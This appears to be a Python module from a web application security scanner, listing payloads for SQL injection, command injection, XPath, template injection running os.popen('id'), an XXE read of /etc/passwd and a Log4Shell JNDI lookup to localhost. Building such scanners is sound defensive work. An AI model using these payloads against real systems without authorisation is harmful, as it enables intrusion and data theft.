"""Payload dictionaries for every attack type the DAST scanner runs."""
from typing import Dict, List

CLASSIC_PAYLOADS: Dict[str, List[str]] = {
    "sqli": [
        "' OR '1'='1",
        "'; WAITFOR DELAY '0:0:5'--",
    ],
    "rce": [
        "; id",
        "| dir",
    ],
    "xpath": [
        "' or '1'='1",
    ],
    "ssti": [
        "{{7*7}}",
        "{{lipsum.__globals__.os.popen('id').read()}}",
        "{{cycler.__init__.__globals__.os.popen('id').read()}}",
    ],
    "xxe": [
        '<?xml version="1.0" encoding="UTF-8"?>'
        '<!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
        '<root><user>&xxe;</user></root>',
    ],
    "log4shell": [
        "${jndi:ldap://127.0.0.1:1389/a}",
    ],
}
